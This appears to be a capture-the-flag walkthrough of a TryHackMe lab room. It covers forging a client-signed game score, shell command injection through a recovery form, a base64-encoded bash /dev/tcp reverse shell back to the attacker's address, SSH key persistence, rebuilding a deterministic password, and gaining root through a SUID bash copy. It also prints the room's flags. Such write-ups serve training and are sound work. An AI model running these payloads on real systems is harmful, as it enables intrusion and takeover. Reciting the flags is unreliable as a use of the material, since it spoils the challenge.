# **Side Quest 1: The Unwinnable Game**
Room: https://tryhackme.com/room/sq1-the-unwinnable-game-se4d

**Author:** xG//05t\
**Date:** December 5, 2026\
**Event:** Advent of Cyber 2026 Side Quests (TryHackMe)

> **Disclaimer:** This walkthrough is for educational purposes only. All activity took place inside the TryHackMe Advent of Cyber 2026 lab environment against the room's single target box at `10.67.163.44`, reached over the TryHackMe VPN from a Kali attack box at `192.168.160.240`.

> **Note:** The rules of engagement for this room state that no flag needs a wordlist, an external service, or a brute force attack. Every step below uses only what the box and the browser expose. The uplink host recovered in Section 10 is outside the room's scope and was recorded, not contacted.

# **The Story**

Five Wareville red teamers head up to a cabin in Cypher Creek for a quiet month off. At the diner, Sheriff Hashley tells them about the town's last five winters. One winter the whole town was locked up: tills, records, everything. A ransom portal went up in the square with one condition. Beat the game and the files come back. Nobody has ever won, and the town says the Yeti is behind it.

The objective is to take back the town's files, get onto the machine behind the portal, and find out who really runs it. The intro gives the approach away: the way in is not beating the Yeti's game, it is refusing to play it fair.

# **Summary**

The box exposes SSH and a Flask application on port `31337`. The portal runs a whack-a-mole game that becomes physically unwinnable after a few rounds. The client signs its final score with an HMAC, but the HMAC key is hardcoded in `game.js`, so any score can be signed and submitted directly to `/api/score`. Round number scores of `100` and above win, sets a signed Flask session cookie of `{"won":true}`, and unlocks `/vault`, which holds the first flag and a file recovery form. The `household` parameter of that form is passed into a shell command running `/opt/cypher-stream/recover.sh`, which gives command injection and a reverse shell as `relay`. The relay user's `.bash_history` leads to `/opt/cypher-stream/`, where `flag_enum.txt` sits next to `keygen.py`, a deterministic password generator for the `operator` account built from the hostname and a hardcoded salt. Running it gives the `operator` password. `operator` has no sudo, but a root owned maintenance runner executes any regular file owned by `operator` in `/home/operator/maintenance/` with `/bin/bash` as root. Dropping a task there produces a SUID copy of `bash`, root access, the final flag, and a `callback.conf` naming the relay's real operator: `the_bandit_yeti`.

| Question | Flag |
|---|---|
| Q1: Claim the prize the game always promised | `THM{never_trust_a_client_side_scoreboard}` |
| Q2: Your first foothold on the machine | `THM{the_stream_gives_up_its_files}` |
| Q3: The relay left notes to itself | `THM{the_key_was_hiding_in_the_comments}` |
| Q4: The same recipe, every time | `THM{same_recipe_every_time}` |
| Q5: Who really runs the relay | `THM{the_yeti_trusted_too_soon}` |

# **Attack Chain**

```
Port scan                                   22/ssh, 31337/http (Werkzeug, Flask)
          |
          v
Read client JS                              game.js -> SCORE_SECRET = "yeti-loves-round-numbers"
          |
          v
Forge signed score                          HMAC-SHA256(secret, "100") -> /api/score -> won:true
          |
          v
Open the vault                              /vault -> Q1 flag, household recovery form
          |
          v
Command injection                           household=x;<cmd> -> recover.sh -> uid=1001(relay)
          |
          v
Reverse shell as relay                      base64 bash payload -> penelope on 443 -> Q2 flag
          |
          v
Read relay's notes                          .bash_history -> /opt/cypher-stream -> Q3 flag
          |
          v
Rebuild operator password                   keygen.py: sha256(hostname + salt)[:16] -> su operator -> Q4 flag
          |
          v
Abuse root maintenance runner               ~/maintenance/t.sh run as root -> SUID bash
          |
          v
Root                                        /root/root.txt -> Q5 flag, callback.conf -> the_bandit_yeti
```

# **1. Reconnaissance**

`rustscan` finds the open ports and hands them to `nmap` for default scripts and version detection:

```bash
rustscan -a $IP --ulimit 5000 -b 2500 -- -sC -sV -oN sq1.nmap
```

```
PORT      STATE SERVICE REASON         VERSION
22/tcp    open  ssh     syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
31337/tcp open  http    syn-ack ttl 62 Werkzeug httpd 3.1.9 (Python 3.12.3)
| http-methods: 
|_  Supported Methods: OPTIONS GET HEAD
|_http-title: Cypher Creek Ransom Portal
|_http-server-header: Werkzeug/3.1.9 Python/3.12.3
```

Two services. OpenSSH 9.6p1 on Ubuntu 24.04 is a current, patched build, so it is the place to use credentials or a key once they turn up. The Werkzeug server header on Python 3.12 points to a Flask application, which carries two useful facts: Flask session cookies are signed but not encrypted, so their contents are readable, and a Python web app that calls out to the system does it through `subprocess` or `os.system`.

# **2. The Ransom Portal**

`http://10.67.163.44:31337/` serves the Yeti's game: a 3x3 grid, a score counter, a Play button, and the instruction "Click the Yeti before he vanishes." The page loads two scripts:

```html
<script src="/static/sha256.js"></script>
<script src="/static/game.js"></script>
```

A whack-a-mole game has no reason to need SHA-256 in the browser. That points straight at a client-side integrity check on the score.

## **2.1 sha256.js**

`sha256.js` is a standard pure JavaScript implementation of SHA-256 and HMAC-SHA256, exposing `hmacSha256Hex(keyStr, msgStr)` to the page. Run under Node, it produces the same SHA-256 and HMAC-SHA256 output as Node's built in `crypto` module, so the algorithm is unmodified and `openssl` can reproduce its signatures.

## **2.2 game.js**

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
...
function nextRound() {
  if (!gameActive) return;
  round++;
  const windowMs = Math.max(1000 * Math.pow(0.75, round - 1), 10);
  ...
  timeoutHandle = setTimeout(endGame, windowMs);
}
...
async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  const data = await res.json();
  ...
  if (data.won) {
    resultEl.textContent = data.message + " Redirecting to the vault...";
    setTimeout(() => {
      window.location.href = "/vault";
    }, 1200);
  }
  ...
}
```

Three findings:

1. **The game is unwinnable by design.** The Yeti stays up for `1000 * 0.75^(round - 1)` milliseconds. Round 7 gives about 178 ms, which is below human reaction time. Round 14 gives about 24 ms. From round 18 on the window sits at the 10 ms floor.
2. **The integrity check is not a check.** The score is signed with HMAC-SHA256, but the key, `yeti-loves-round-numbers`, ships to every visitor in `game.js`. Anyone who can read the page can sign any score.
3. **The win condition lives on the server.** The client never says what score wins. It submits `{score, sig}` to `/api/score` and redirects to `/vault` if the response contains `won: true`. The secret's name, "yeti loves round numbers", is the hint for what to submit.

# **3. Forging the Winning Score**

## **3.1 Signing from the Browser Console**

Every function from both scripts is already loaded in the page, so the DevTools console can sign and submit a score without rebuilding anything:

```javascript
async function tryScore(s) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(s));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: s, sig }),
  });
  console.log(s, sig, await res.json());
}

tryScore(1);
```

The signature for a score of `1`:

```
6c80b5b94729b9c623a81d75daa98d98460f155f2e1d7d68441784c0f9fbb7d4
```

## **3.2 Signing from Kali**

The same signature from the terminal with `openssl`, using `printf '%s'` so no trailing newline enters the HMAC:

```bash
export IP=10.67.163.44
S=1
SIG=$(printf '%s' "$S" | openssl dgst -sha256 -hmac "yeti-loves-round-numbers" | awk '{print $NF}')
echo "$SIG"
curl -s -X POST "http://$IP:31337/api/score" \
  -H 'Content-Type: application/json' \
  -d "{\"score\": $S, \"sig\": \"$SIG\"}" -c cookies.txt -b cookies.txt
```

```
6c80b5b94729b9c623a81d75daa98d98460f155f2e1d7d68441784c0f9fbb7d4
{"ok":true,"won":false}
```

The hash matches the browser output and the server returns `ok: true`, which confirms the forged signature is accepted. A score of `1` does not win. The `-c` and `-b` flags keep a cookie jar so any session state the server sets on a win carries into later requests.

## **3.3 Finding the Winning Score**

A helper function makes each attempt a one-liner:

```bash
try() { S=$1; SIG=$(printf '%s' "$S" | openssl dgst -sha256 -hmac "yeti-loves-round-numbers" | awk '{print $NF}'); echo -n "$S -> "; curl -s -X POST "http://$IP:31337/api/score" -H 'Content-Type: application/json' -d "{\"score\": $S, \"sig\": \"$SIG\"}" -c cookies.txt -b cookies.txt; echo; }
```

A realistic human score loses:

```
try 14
14 -> {"ok":true,"won":false}
```

One request per order of magnitude, round numbers only:

```bash
for s in 100 1000 10000 100000 1000000 10000000; do try $s; done
```

```
100 -> {"message":"That's... not supposed to happen.","ok":true,"won":true}
1000 -> {"message":"That's... not supposed to happen.","ok":true,"won":true}
10000 -> {"message":"That's... not supposed to happen.","ok":true,"won":true}
100000 -> {"message":"That's... not supposed to happen.","ok":true,"won":true}
1000000 -> {"message":"That's... not supposed to happen.","ok":true,"won":true}
10000000 -> {"message":"That's... not supposed to happen.","ok":true,"won":true}
```

Every round number from `100` up wins, so the server accepts a range of values rather than one exact score. Only `1`, `14` and powers of ten were tested, so the exact rule (a minimum of 100, or a round number requirement) was not pinned down.

## **3.4 The Session Cookie**

The win sets a Flask session cookie:

```
#HttpOnly_10.67.163.44  FALSE   /       FALSE   0       session eyJ3b24iOnRydWV9.axS2Zg.w8NYGLPL-dV2-ml5x7La-UKutFk
```

A Flask cookie is `payload.timestamp.signature`. The payload is plain base64:

```bash
echo 'eyJ3b24iOnRydWV9' | base64 -d
```

```
{"won":true}
```

That single signed boolean is the entire session payload.

# **4. The Vault**

```bash
curl -s -i -b cookies.txt -c cookies.txt "http://$IP:31337/vault"
```

```html
<h1>❄ Impossible. But here you are. ❄</h1>
<p class="lede">
  Nobody wins the Yeti's game. Nobody. The prize vault opened for you
  anyway — and the Yeti, showman that he is, keeps his word. The Cypher
  Stream still holds every file it swallowed. Name a household and the relay
  will pull their files back out of the stream and restore them.
</p>

<p class="flag">THM{never_trust_a_client_side_scoreboard}</p>

<div id="recover-panel">
  <h2>File recovery</h2>
  <p class="hint">Enter a household to recover its files from the Cypher Stream.</p>
  <form id="recover-form">
    <input type="text" id="household" name="household" placeholder="e.g. creekside_inn" autocomplete="off">
    <button type="submit">Recover</button>
  </form>
  <pre id="recover-output"></pre>
</div>
```

**Q1:** Claim the prize the game always promised. `THM{never_trust_a_client_side_scoreboard}`

The vault also exposes a new feature: a file recovery form. Its placeholder, `creekside_inn`, is a real household name, which makes a ready baseline input.

# **5. Command Injection in File Recovery**

## **5.1 vault.js**

```bash
curl -s "http://$IP:31337/static/vault.js"
```

```javascript
document.getElementById("recover-form").addEventListener("submit", async (e) => {
  e.preventDefault();
  const household = document.getElementById("household").value;
  const res = await fetch("/api/recover", {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: "household=" + encodeURIComponent(household),
  });
  const data = await res.json();
  document.getElementById("recover-output").textContent = data.output || data.error || "";
});
```

No client-side filtering. Input goes to `/api/recover` as a form field and the server returns `output` or `error`.

## **5.2 Baseline**

`creekside_inn` comes from the recovery form itself. The input field in the vault HTML carries `placeholder="e.g. creekside_inn"`, and developers often use real data as their placeholder examples. Testing it first establishes what a successful recovery looks like before any malformed input goes in. A known good household is also the better carrier for the injection probes in Section 5.3: `recover.sh` runs its full success path, so any output that does not belong to that path came from the injected command and not from the script. `test` is used separately to see the failure path. A valid household is a convenience, not a requirement: the injection works with any value, and Section 5.4 uses `x` as the household for exactly that reason.

The `rec` helper wraps the request. `--data-urlencode` handles encoding so special characters pass through untouched, and the cookie jar carries the `{"won":true}` session in case the endpoint checks it.

```bash
rec() { curl -s -X POST "http://$IP:31337/api/recover" -b cookies.txt --data-urlencode "household=$1"; echo; }

rec creekside_inn
```

```
[recover] searching the Cypher Stream for 'creekside_inn'...
[recover] found creekside_inn.enc (349 bytes)
[recover] decrypting bundle from the stream...
[recover] restoring files to creekside_inn... done.
[recover] creekside_inn's files are back. The Yeti keeps his word.
```

The `[recover]` prefix on every line is log output from an external program, not a string built in Python. The input appears in a filename (`creekside_inn.enc`) and a restore target, so it is used to build paths or a command line.

## **5.3 Probing**

```bash
rec test
```

```
[recover] searching the Cypher Stream for 'test'...
[recover] no bundle for 'test' in the stream.
[recover] check the household name and try again.
```

A single quote breaks it:

```bash
rec "creekside_inn'"
```

```
{"output":"Command '/opt/cypher-stream/recover.sh creekside_inn'' returned non-zero exit status 2."}
```

That error string is the format of Python's `subprocess.CalledProcessError`, and exit status 2 from an unmatched quote is a shell syntax error. The backend passes the input unquoted into a shell command line: `/opt/cypher-stream/recover.sh <household>`. It also leaks the script path.

A command separator confirms execution:

```bash
rec 'creekside_inn;id'
```

```
[recover] searching the Cypher Stream for 'creekside_inn'...
[recover] found creekside_inn.enc (349 bytes)
[recover] decrypting bundle from the stream...
[recover] restoring files to creekside_inn... done.
[recover] creekside_inn's files are back. The Yeti keeps his word.
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

A traversal probe returns the normal not found message. With command execution already confirmed, path traversal was not pursued further:

```bash
rec '../creekside_inn'
```

```
[recover] searching the Cypher Stream for '../creekside_inn'...
[recover] no bundle for '../creekside_inn' in the stream.
[recover] check the household name and try again.
```

## **5.4 Exit Status Gotcha**

Chaining commands that end in a failure throws away all output:

```bash
rec 'x;echo $HOME; ls -la ~; ls -la ~/.ssh 2>&1'
```

```
{"output":"Command '/opt/cypher-stream/recover.sh x;echo $HOME; ls -la ~; ls -la ~/.ssh 2>&1' returned non-zero exit status 2."}
```

The backend raises when the whole command line exits non-zero. The last command decides that status, and `ls` returns 2 when it cannot access its target, so `~/.ssh` was missing or unreadable at that point and the exception replaced the output. Ending every chain with `; true` avoids this. A chain that ends on a successful command returns normally:

```bash
rec 'x;which python3 bash nc busybox 2>&1'
```

```
[recover] searching the Cypher Stream for 'x'...
[recover] no bundle for 'x' in the stream.
[recover] check the household name and try again.
/usr/bin/python3
/usr/bin/bash
/usr/bin/nc
/usr/bin/busybox
```

Using `x` as the household keeps the `recover.sh` portion of the output short.

# **6. Foothold as relay**

## **6.1 Reverse Shell**

The listener is `penelope` on the VPN interface:

```bash
penelope -i tun0 -p 443
```

The payload is base64 encoded so none of its special characters have to survive the trip through form encoding and two shells. The injected command runs under `/bin/sh`, which has no `/dev/tcp`, so the decoded payload is piped into `bash` explicitly:

```bash
LHOST=$(ip -4 addr show tun0 | grep -oP '(?<=inet )[\d.]+')
B64=$(printf 'bash -i >& /dev/tcp/%s/443 0>&1' "$LHOST" | base64 -w0)
echo "$LHOST  $B64"
```

```
192.168.160.240  YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjE2MC4yNDAvNDQzIDA+JjE=
```

```bash
rec "x;echo $B64|base64 -d|bash >/dev/null 2>&1 & true"
```

`>/dev/null 2>&1 &` detaches the shell so the Flask worker is not left waiting on its output, and `& true` gives the command line a zero exit status.

```
[+] [New Reverse Shell] => tryhackme-2404 10.67.163.44 Linux-x86_64 👤 relay(1001) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
relay@tryhackme-2404:~/relay-app$ whoami
relay
```

`penelope` deploys its agent through `python3` and upgrades the session to a full PTY. The host is Ubuntu 24.04.1 LTS with hostname `tryhackme-2404`.

## **6.2 SSH Persistence**

> **Note:** This step is not required to complete the room. No flag depends on it, and every later step runs from the `penelope` session. It is standard practice on any engagement: a reverse shell dies with a dropped VPN, a killed worker process, or a box reset, and a key in `authorized_keys` gets back in over SSH without replaying the exploit chain.

A dedicated key on Kali:

```bash
ssh-keygen -t ed25519 -f ~/.ssh/sq1 -C "SQ1: The Unwinnable Game"
```

The public key went into `~relay/.ssh/authorized_keys` from the reverse shell, and access is confirmed with:

```bash
ssh -i .ssh/sq1 relay@10.67.163.44
```

The `penelope` session stayed the primary shell, with SSH as the backup.

## **6.3 user.txt**

```
relay@tryhackme-2404:~$ ls -lah
total 48K
drwxr-x--- 6 relay relay 4.0K Dec  6 02:09 .
drwxr-xr-x 5 root  root  4.0K Sep 29 05:48 ..
-rw------- 1 relay relay  164 Sep 29 06:41 .bash_history
-rw-r--r-- 1 relay relay  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 relay relay 3.7K Feb 25  2020 .bashrc
drwxrwxr-x 3 relay relay 4.0K Dec  6 02:09 .cache
-rw-r--r-- 1 relay relay  807 Feb 25  2020 .profile
drwx------ 2 relay relay 4.0K Dec  6 02:09 .ssh
-rw------- 1 relay relay  955 Dec  6 02:09 .viminfo
drwxrwxr-x 4 relay relay 4.0K Nov  5 12:07 relay-app
-rw-r----- 1 relay relay   35 Nov  5 12:07 user.txt
drwxrwxr-x 5 relay relay 4.0K Sep 29 05:48 venv
relay@tryhackme-2404:~$ cat user.txt 
THM{the_stream_gives_up_its_files}
```

The `.ssh`, `.cache` and `.viminfo` entries dated `Dec 6 02:09` UTC (21:09 local) match the time the SSH key was added in Section 6.2 and are artifacts of this session, not clues. The `.bash_history` dated `Sep 29` belongs to the box author.

**Q2:** Your first foothold on the machine. `THM{the_stream_gives_up_its_files}`

# **7. The Relay's Notes**

## **7.1 .bash_history**

```
whoami
ls -al
cd ..
ls -al
cat user.txt
cd /opt
ls -al
cd cypher-stream
ls -al
python3 keygen.py
cat flag_enum.txt
cat keygen.py
python3 keygen.py
su operator
exit
```

The history is a map of the rest of the box: everything happens in `/opt/cypher-stream/`, `keygen.py` was run, read, and run again, and the very next action was `su operator`.

## **7.2 /opt/cypher-stream**

```
ls -la /opt/cypher-stream/
total 28
drwxr-x--- 3 relay relay 4096 Nov  5 12:07 .
drwxr-xr-x 3 root  root  4096 Sep 29 05:48 ..
-rwxr-x--- 1 relay relay   40 Nov  5 12:07 flag_enum.txt
-rwxr-x--- 1 relay relay  730 Sep 29 06:54 keygen.py
drwxr-x--- 2 relay relay 4096 Sep 29 05:48 queue
-rwxr-x--- 1 relay relay  876 Oct 26 18:13 recover.sh
-rw-r--r-- 1 root  root  1087 Sep 29 06:54 relay-maintenance-runner.py
```

```
relay@tryhackme-2404:~$ cat /opt/cypher-stream/flag_enum.txt
THM{the_key_was_hiding_in_the_comments}
```

**Q3:** The relay left notes to itself. `THM{the_key_was_hiding_in_the_comments}`

The flag text points at the next step: the developer's comments in `keygen.py`.

# **8. The Same Recipe, Every Time**

## **8.1 keygen.py**

```python
#!/usr/bin/env python3
"""
Cypher Stream relay. Operator key rotation utility.

Internal tool. Regenerates the operator maintenance account's password
whenever the relay is re-imaged, so we never ship the same password twice
across deployments. Derives from the box's own hostname plus our fixed
rotation salt. Deterministic, no state to lose, no secret to leak in
a config file.

Do not commit the salt anywhere public. (B.)
"""
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"


def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]


if __name__ == "__main__":
    print(operator_password())
```

The `operator` password is `sha256(hostname + "ransommit-cypher-2026")[:16]`. The docstring claims there is "no secret to leak", but neither input is secret: the hostname is in every shell prompt and the salt sits in a script readable by `relay`. Anyone who can read the script can rebuild the password on demand, and it comes out the same every time on the same host.

`socket.gethostname()` returns the hostname of whichever machine runs the script, so it has to run on the target (or be fed `tryhackme-2404` explicitly). Running a local copy on Kali hashes `kali` and gives the wrong password.

The account exists:

```
grep operator /etc/passwd
operator:x:1002:37::/home/operator:/bin/bash
```

## **8.2 Becoming operator**

```
relay@tryhackme-2404:/opt/cypher-stream$ ./keygen.py 
88986b5ea2e6d9c5
relay@tryhackme-2404:/opt/cypher-stream$ su - operator
Password: 
operator@tryhackme-2404:~$ ls -lah
total 32K
drwxr-x--- 3 operator operator 4.0K Nov  5 12:07 .
drwxr-xr-x 5 root     root     4.0K Sep 29 05:48 ..
-rw-r--r-- 1 operator operator  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 operator operator 3.7K Feb 25  2020 .bashrc
-rw-r--r-- 1 operator operator  807 Feb 25  2020 .profile
-rw-r--r-- 1 operator operator    0 Sep 29 05:49 .sudo_as_admin_successful
-rw-r----- 1 operator operator  240 Sep 29 06:54 README
drwx------ 2 operator operator 4.0K Oct 26 18:04 maintenance
-rw-r----- 1 operator operator   28 Nov  5 12:07 operator.txt
operator@tryhackme-2404:~$ cat operator.txt 
THM{same_recipe_every_time}
```

`su` does not echo the password. The value entered at the prompt is the `keygen.py` output, `88986b5ea2e6d9c5`.

**Q4:** The same recipe, every time. `THM{same_recipe_every_time}`

## **8.3 No sudo**

`.sudo_as_admin_successful` shows `operator` once used sudo, but the privilege is gone:

```
operator@tryhackme-2404:~$ sudo -ll
[sudo] password for operator: 
Sorry, user operator may not run sudo on tryhackme-2404.
```

The README explains what replaced it:

```
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

Note the signature. `keygen.py` was signed `(B.)`. This one is signed `(Y.)`.

# **9. Root via the Maintenance Runner**

## **9.1 relay-maintenance-runner.py**

The one root owned, world readable file in `/opt/cypher-stream/`:

```python
#!/usr/bin/env python3
"""
Relay maintenance runner.

The operator account is not trusted with sudo. Anything operator needs
done that requires root gets dropped in their maintenance directory
instead and actioned on the next pass.
"""
import os
import pwd
import stat
import subprocess
import time

TASKS_DIR = "/home/operator/maintenance"
OPERATOR_UID = pwd.getpwnam("operator").pw_uid


def process_once():
    if not os.path.isdir(TASKS_DIR):
        return
    for name in os.listdir(TASKS_DIR):
        path = os.path.join(TASKS_DIR, name)
        try:
            st = os.lstat(path)
        except FileNotFoundError:
            continue
        if not stat.S_ISREG(st.st_mode):
            continue
        if st.st_uid != OPERATOR_UID:
            continue
        time.sleep(2)
        try:
            subprocess.run(["/bin/bash", path], timeout=10)
        except Exception:
            pass
        try:
            os.remove(path)
        except FileNotFoundError:
            pass


if __name__ == "__main__":
    while True:
        process_once()
        time.sleep(3)
```

Every 3 seconds the runner walks `/home/operator/maintenance/`. Symlinks and non-regular files are skipped by `lstat` plus `S_ISREG`, and files not owned by `operator` are skipped by the UID check. Anything left is executed with `/bin/bash` as root under a 10 second timeout and then deleted. Output is not captured anywhere `operator` can read it. Taking away sudo and replacing it with "root runs whatever operator drops in a folder" hands `operator` unrestricted root execution anyway.

> **Note:** The `time.sleep(2)` between the ownership checks and execution is a time of check to time of use window. It was not needed here because `operator` already passes the checks legitimately.

## **9.2 Proof of Execution**

A harmless task first, writing `id` somewhere readable:

```bash
cat > ~/maintenance/test.sh <<'EOF'
id > /tmp/mt_proof.txt
chmod 644 /tmp/mt_proof.txt
EOF
sleep 8; cat /tmp/mt_proof.txt; ls -la ~/maintenance/
```

```
uid=0(root) gid=0(root) groups=0(root)
total 8
drwx------ 2 operator operator 4096 Dec  6 02:39 .
drwxr-x--- 3 operator operator 4096 Nov  5 12:07 ..
```

Root execution confirmed, and `test.sh` is gone.

## **9.3 SUID bash**

A SUID copy of `bash` outlasts the 10 second timeout and needs no callback. The copy goes in a private `mktemp` directory:

```
operator@tryhackme-2404:~$ mktemp -d
/tmp/tmp.VUKSLPBRMD
operator@tryhackme-2404:~$ cat > ~/maintenance/t.sh <<'EOF'
cp /bin/bash /tmp/tmp.VUKSLPBRMD/bash && chmod 4755 /tmp/tmp.VUKSLPBRMD/bash
EOF
operator@tryhackme-2404:~$ ls -la /tmp/tmp.VUKSLPBRMD/bash
-rwsr-xr-x 1 root root 1446024 Dec  6 02:47 /tmp/tmp.VUKSLPBRMD/bash
operator@tryhackme-2404:~$ /tmp/tmp.VUKSLPBRMD/bash -p
bash-5.2#
```

`-p` stops `bash` from dropping its effective UID. The shell runs with `euid=0` but keeps `operator`'s environment, which is why a bare `cd` still lands in `/home/operator`.

## **9.4 root.txt**

```
bash-5.2# cd /root
bash-5.2# ls -lah
total 44K
drwx------  6 root root 4.0K Nov  5 12:09 .
drwxr-xr-x 22 root root 4.0K Dec  6 00:30 ..
-rw-------  1 root root    5 Feb 17  2026 .bash_history
-rw-r--r--  1 root root 3.1K Dec  5  2019 .bashrc
drwx------  2 root root 4.0K Oct 26 17:57 .cache
drwxr-xr-x  3 root root 4.0K Oct 22  2024 .local
-rw-r--r--  1 root root  161 Dec  5  2019 .profile
drwx------  2 root root 4.0K Oct 22  2024 .ssh
-rw-------  1 root root  219 Sep 29 06:54 callback.conf
-rw-------  1 root root   31 Nov  5 12:07 root.txt
drwxr-xr-x  4 root root 4.0K Oct 22  2024 snap
bash-5.2# cat root.txt 
THM{the_yeti_trusted_too_soon}
```

**Q5:** Who really runs the relay. `THM{the_yeti_trusted_too_soon}`

# **10. Who Runs the Relay**

```
bash-5.2# cat callback.conf 
# cypher-stream uplink, do not disable, the Yeti checks this hourly
uplink_host = relay.mt-ransommit.summit
uplink_port = 9443
operator    = the_bandit_yeti
note        = "the town pays the toll or the town stays dark"
```

The relay's operator is `the_bandit_yeti`. That resolves the two signatures: `(B.)` on `keygen.py` and `(Y.)` on the operator README are the Bandit and the Yeti, the same actor. The uplink host `relay.mt-ransommit.summit` shares its name with the keygen salt, `ransommit-cypher-2026`, tying the password scheme and the command and control channel to one operation. The header comment says the Yeti checks this config hourly.

| Indicator | Value |
|---|---|
| Uplink host | `relay.mt-ransommit.summit` |
| Uplink port | `9443` |
| Operator handle | `the_bandit_yeti` |
| Config check interval | Hourly |
| Shared salt | `ransommit-cypher-2026` |

The uplink is outside the room's scope and was not resolved or contacted.

# **11. Artifacts Left on Target**

| Artifact | Created by |
|---|---|
| Public key in `/home/relay/.ssh/authorized_keys` | SSH persistence, Section 6.2 |
| `/tmp/mt_proof.txt` | Runner proof task, Section 9.2 |
| `/tmp/tmp.VUKSLPBRMD/bash` (SUID root) | Privilege escalation, Section 9.3 |
| `penelope` agent process | Reverse shell, Section 6.1 |

Removal from the root shell:

```bash
rm -rf /tmp/tmp.VUKSLPBRMD /tmp/mt_proof.txt
sed -i '/SQ1: The Unwinnable Game/d' /home/relay/.ssh/authorized_keys
```

# **12. Command Reference**

| Phase | Command | Purpose |
|---|---|---|
| Recon | `rustscan -a $IP --ulimit 5000 -b 2500 -- -sC -sV -oN sq1.nmap` | Fast port discovery handed to `nmap` scripts and version detection |
| Score forgery | `hmacSha256Hex(SCORE_SECRET, String(s))` | Sign a score from the browser console with the page's own code |
| Score forgery | `printf '%s' "$S" \| openssl dgst -sha256 -hmac "<key>"` | HMAC-SHA256 from the terminal, no trailing newline |
| Score forgery | `curl -s -X POST ... -c cookies.txt -b cookies.txt` | Submit the forged score and keep the session cookie |
| Session | `echo '<payload>' \| base64 -d` | Read a Flask session cookie payload |
| Injection | `curl -s -X POST ... --data-urlencode "household=x;<cmd>; true"` | Command injection with a zero exit status |
| Shell | `penelope -i tun0 -p 443` | Catch and auto upgrade the reverse shell |
| Shell | `echo <b64>\|base64 -d\|bash >/dev/null 2>&1 &` | Quote safe, detached reverse shell through the injection |
| Persistence | `ssh-keygen -t ed25519 -f ~/.ssh/sq1` | Dedicated key for backup access |
| Lateral | `./keygen.py` then `su - operator` | Rebuild the deterministic `operator` password |
| Privesc | `cat > ~/maintenance/t.sh` | Queue a task for the root runner |
| Privesc | `cp /bin/bash <dir>/bash && chmod 4755 <dir>/bash` | SUID shell from the root task |
| Privesc | `<dir>/bash -p` | Keep the effective UID of root |

# **Epilogue**

The Yeti's game was never meant to be won, and it never had to be. The scoreboard trusted the browser, the browser carried the key, and the prize vault trusted whatever household name it was handed. Every layer behind it repeated the same mistake: a password that was "deterministic, no secret to leak" built from two values anyone on the box could read, and a root runner that replaced sudo with a folder. The Bandit wrote the recipe, the Yeti wrote the rules, and they turned out to be the same person.

Sheriff Hashley was right. It was the Yeti all along, and now there is an uplink, a handle, and a summit to prove it.
